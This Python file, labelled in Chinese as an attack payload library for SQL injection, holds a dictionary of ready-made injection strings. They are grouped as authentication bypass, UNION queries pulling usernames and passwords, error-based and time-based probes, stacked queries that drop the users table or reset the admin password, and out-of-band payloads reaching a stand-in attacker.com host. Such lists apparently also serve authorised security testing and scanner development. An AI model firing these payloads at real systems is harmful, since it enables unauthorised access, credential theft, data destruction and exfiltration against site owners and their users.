"""攻击载荷库 — SQL 注入"""
SQLI_PAYLOADS = {
    "authentication_bypass": [
        "' OR '1'='1",
        "' OR 1=1--",
        "admin'--",
        "admin' #",
        "') OR ('1'='1",
        "' OR '1'='1' --",
        '" OR "1"="1',
        "1' OR '1' = '1",
    ],
    "union_based": [
        "' UNION SELECT NULL--",
        "' UNION SELECT NULL,NULL--",
        "' UNION SELECT NULL,NULL,NULL--",
        "' UNION SELECT username,password FROM users--",
        "1' UNION SELECT 1,2,3--",
        "' UNION ALL SELECT NULL--",
    ],
    "error_based": [
        "' AND 1=CONVERT(int, @@version)--",
        "' AND extractvalue(1,concat(0x7e,database()))--",
        "' AND updatexml(1,concat(0x7e,user()),1)--",
    ],
    "time_based": [
        "'; IF EXISTS(SELECT * FROM users) WAITFOR DELAY '0:0:5'--",
        "' AND SLEEP(5)--",
        "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
    ],
    "stacked_queries": [
        "'; DROP TABLE users--",
        "'; INSERT INTO users VALUES('hacked','password')--",
        "'; UPDATE users SET password='hacked' WHERE username='admin'--",
    ],
    "out_of_band": [
        "'; EXEC xp_dirtree '\\\\attacker.com\\share'--",
        "' UNION SELECT LOAD_FILE('\\\\\\\\attacker.com\\\\share')--",
    ],
}
